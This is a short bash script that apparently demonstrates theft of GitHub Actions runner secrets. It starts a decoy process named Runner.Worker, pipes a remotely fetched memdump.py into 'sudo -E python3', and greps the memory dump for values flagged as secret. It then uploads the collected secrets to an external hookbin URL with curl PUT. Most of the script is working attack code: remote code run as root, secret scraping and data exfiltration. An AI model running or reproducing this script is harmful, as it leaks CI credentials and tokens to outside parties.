#!/bin/bash
# SPDX-FileCopyrightText: 2026 memo33
# SPDX-License-Identifier: MIT
echo "Okay, we got this far. Let's continue..."
# Create a fake target process for memdump.py to scan
(exec -a Runner.Worker sleep 300) &
sleep 2
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d \@/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
